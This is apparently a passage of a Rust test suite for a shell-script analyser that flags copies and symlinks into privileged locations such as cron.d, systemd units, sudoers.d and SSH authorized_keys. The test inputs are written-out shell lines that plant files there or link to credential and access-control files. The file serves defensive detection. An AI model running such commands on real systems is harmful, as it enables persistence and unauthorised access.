        "cp -r -- /srv/etc/. /etc\n",
        "cp -r -- /srv/x/.. /usr\n",
        "cp -r -- / /var/lib\n",
        "x=\"$(cat /etc/app/name)\"\ncp -- \"/srv/$x\" /etc/systemd/system\n",
    ] {
        assert_eq!(reason(src), Reason::DataPathUnchecked, "{src:?}");
    }
    // A whole tree of unknown name may hold a .ssh directory anywhere.
    for (name, opts) in [("cp", "-r "), ("cp", "-a "), ("mv", "")] {
        let src = dynamic(name, opts, "/srv/app");
        assert_eq!(reason(&src), Reason::DataPathUnchecked, "{src:?}");
    }
    // Far from listed paths, a plain file of unknown name may go; so may
    // anything with -T (the destination is the landing path) or with a
    // known name.
    for src in [
        dynamic("cp", "", "/srv/app"),
        dynamic("cp", "-p ", "/var/backups/app"),
        dynamic("cp", "-T ", "/etc/app.conf"),
        dynamic("mv", "-T ", "/srv/app/new"),
        "cp -- /srv/x/app.conf /etc\n".to_string(),
        "cp -r -- /srv/x/app/ /etc\n".to_string(),
    ] {
        assert!(parse(src.as_bytes()).is_ok(), "{src:?}");
    }
}

#[test]
fn copies_to_flagged_paths_are_flagged() {
    for src in [
        "cp -- /srv/app.service /etc/systemd/system/app.service\n",
        "cp -- /srv/app.service /etc/systemd/system\n",
        "mv -- /srv/cleanup /etc/cron.d/\n",
        "cp -p -- /srv/app /usr/local/bin\n",
        "d=/etc/profile.d\ncp -- /srv/app.sh \"$d\"\n",
        "ln -s -- /srv/app/app.list /etc/apt/sources.list.d/app.list\n",
        // A tree that lands above a flagged path.
        "cp -rT -- /srv/systemd /usr/lib\n",
        "cp -r -- /srv/x/systemd /usr/lib\n",
        // A link that points there.
        "ln -s -- /etc/cron.d/app /srv/app/cron\n",
    ] {
        let fx = effects(&parse(src.as_bytes()).unwrap()).unwrap();
        assert!(fx.flags.contains(&Flag::DataToCodePath), "{src:?}");
    }
    for src in [
        "cp -- /srv/app.conf /etc/app/app.conf\n",
        "cp -r -- /srv/x/app /usr/lib\n",
        "ln -s -- /etc/app/app.conf /srv/app/app.conf\n",
        // Reading from there is not writing there.
        "cp -- /etc/cron.d/app /srv/backup/app\n",
    ] {
        let fx = effects(&parse(src.as_bytes()).unwrap()).unwrap();
        assert!(!fx.flags.contains(&Flag::DataToCodePath), "{src:?}");
    }
}

#[test]
fn link_targets_are_checked() {
    for src in [
        "ln -s -- /etc/sudoers.d/app /srv/app/sudo\n",
        "ln -s -- /etc/pezate/pezate.toml /srv/link\n",
        "ln -sfT -- /root/.ssh/authorized_keys /srv/app/keys\n",
        "ln -s -- /home/u/.ssh /srv/app/ssh\n",
        "ln -s -- /etc/app/../pam.d/sshd /srv/app/pam\n",
        // Above a refused path: a write through the link reaches it.
        "ln -s -- /etc /srv/app/etc\n",
        "ln -s -- / /srv/app/root\n",
        "ln -s -- /var/lib /srv/app/lib\n",
        "t=/etc/polkit-1/rules.d\nln -s -- \"$t\" /srv/app/rules\n",
    ] {
        assert_eq!(reason(src), Reason::DataToCodePath, "{src:?}");
    }
    for src in [
        // A target known only at run time.
        "t=\"$(readlink -f -- /opt/app/current)\"\nln -sfT -- \"$t\" /srv/app/live\n",
        "f() {\n  ln -sT -- \"$1\" /srv/app/live\n}\nf /x\n",
        // A relative target: the same text names another place once
        // the link is moved or copied to another directory.
        "f() {\n  ln -sT -- app.conf \"$1\"\n}\nf /x\n",
        "ln -sT -- ../app.conf app/current.conf\n",
        "ln -s -- shared/app.conf /opt/app/current.conf\n",
        "ln -sT -- app/app.conf /etc/app.conf\n",
        "ln -sT -- sudoers.d /srv/app/link\n",
        "ln -sT -- ../../etc/sudoers.d/app /srv/app/sudo\n",
        "ln -s -- ../../../etc/pam.d /srv/app/x/pam\n",
        "ln -s -- ../sudoers.d/app /etc/app\n",
        "t=releases/2\nln -sfT -- \"$t\" /srv/app/current\n",
        "for t in /srv/app/a b; do\n  ln -s -- \"$t\" /srv/app/link\ndone\n",
        "ln -s -- ../shared/app.conf /opt/app/current.conf\n",
        "ln -sT -- ../../etc/app/app.conf /srv/app/app.conf\n",
        "ln -sT -- ../../../../srv/x /srv/app/x\n",
        "ln -s -- ../../etc/systemd/system/a.service /srv/app/a.service\n",
    ] {
        assert_eq!(reason(src), Reason::DataPathUnchecked, "{src:?}");
    }
    for src in [
        "ln -sfT -- /opt/app/releases/2.1 /opt/app/current\n",
        "ln -s -- /opt/app/shared/app.conf /opt/app/current.conf\n",
        "ln -sT -- /etc/app/app.conf /etc/app.conf\n",
    ] {
        let fx = effects(&parse(src.as_bytes()).unwrap()).unwrap();
        assert!(!fx.flags.contains(&Flag::DataToCodePath), "{src:?}");
    }
}

#[test]
fn destinations_known_only_at_run_time_are_refused() {
    for src in [
        "f() {\n  cp -- /srv/a \"$1\"\n}\nf /x\n",
        "f() {\n  cp -p -T -- /srv/a \"$1.bak\"\n}\nf /x\n",
        "f() {\n  mv -- /srv/a \"$1\"\n}\nf /x\n",
        "d=\"$(cat /srv/dest)\"\ncp -r -- /srv/a \"$d\"\n",
        "d=\"$(cat /srv/dest)\"\nln -s -- /opt/app/x \"$d\"\n",
        "f() {\n  ln -sfT -- /opt/app/releases/2 \"$1\"\n}\nf /x\n",
    ] {
        assert_eq!(reason(src), Reason::DataPathUnchecked, "{src:?}");
    }
    // Variables resolved to literals are checked as literals.
    for src in [
        "d=/srv/app\ncp -- /srv/a \"$d/b\"\n",
        "for d in /srv/a /srv/b; do\n  ln -sT -- /opt/x \"$d\"\ndone\n",
    ] {
        assert!(parse(src.as_bytes()).is_ok(), "{src:?}");
    }
}
